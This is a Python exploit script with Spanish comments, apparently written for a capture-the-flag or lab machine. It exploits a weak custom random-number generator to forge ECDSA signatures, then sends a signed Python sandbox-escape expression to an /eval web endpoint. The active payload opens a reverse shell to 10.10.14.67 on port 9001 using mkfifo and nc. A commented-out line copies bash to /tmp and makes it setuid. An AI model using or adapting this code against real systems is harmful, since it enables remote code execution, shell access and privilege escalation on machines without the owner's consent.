import random, binascii, requests, signal, sys
from ecdsa import SigningKey, NIST384p

def exit_handler(param1, param2):
    print("\n[+] Saliendo...")
    sys.exit(1)
signal.signal(signal.SIGINT,exit_handler)

def secure_rng(seed): 
    # Taken from the internet - probably secure
    p = 2147483647#Es un número primo de Mersenne (2^31-1)
    g = 2255412

    keyLength = 32
    ret = 0
    #Establece el punto medio (\(1073741823\)) que servirá como umbral de decisión.
    ths = round((p-1)/2)
    for i in range(keyLength*8):
        #Realiza una exponenciación modular. Este es el núcleo matemático del algoritmo, cuya seguridad se basa en la dificultad del problema del logaritmo discreto
        seed = pow(g,seed,p)
        if seed > ths:
            ret += 2**i
    return ret

def sign(msg: str, sk: SigningKey):
    if isinstance(msg, str):
        msg = msg.encode('utf-8')
    return binascii.hexlify(sk.sign(msg))

def main():
    #expr = "[x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'Pattern'][0].__init__.__globals__['__builtins__']['__import__']('os').system('cp /bin/bash /tmp/bash;chmod u+s /tmp/bash')"
    expr = "[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()._module.__builtins__['__import__']('os').system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 10.10.14.67 9001 >/tmp/f')"
    response = 'Bad signature'

    while response == 'Bad signature':
        #Genera un número aleatorio de 128 bits que servirá como semilla inicial (usando el módulo estándar random, que tampoco es seguro para criptografía).
        seed = random.getrandbits(128)
        #Llama a la función vulnerable para obtener un número de 256 bits y le suma 1 (para asegurarse de que el resultado nunca sea 0, 
        # ya que las claves privadas en curvas elípticas no pueden ser cero).
        rand = secure_rng(seed) + 1
        #Crea la clave privada (sk, Signing Key) usando el número rand como exponente secreto sobre la curva elíptica estándar NIST384p.
        sk = SigningKey.from_secret_exponent(rand, curve=NIST384p)
        #Deriva matemáticamente la clave pública (vk, Verifying Key) a partir de la clave privada sk.
        vk = sk.get_verifying_key()
        #Firma el contenido de la variable expr utilizando la clave privada sk, generando la firma digital sig.
        sig = sign(expr, sk)

        try:
            r = requests.post('http://127.0.0.1:81/eval', json={'expr': expr, 'sig': sig})
            response = r.text
            print(f"Probando semilla --> {seed}", end='\r')
        except requests.exceptions.RequestException as e:
            print(f"Error en las peticiones web --> {e}")

    print(f"\n[+]Semilla encontrada --> {seed}")
    print(f"[+]Mostrando respuesta --> {r.text}")

if __name__ == '__main__':
    main()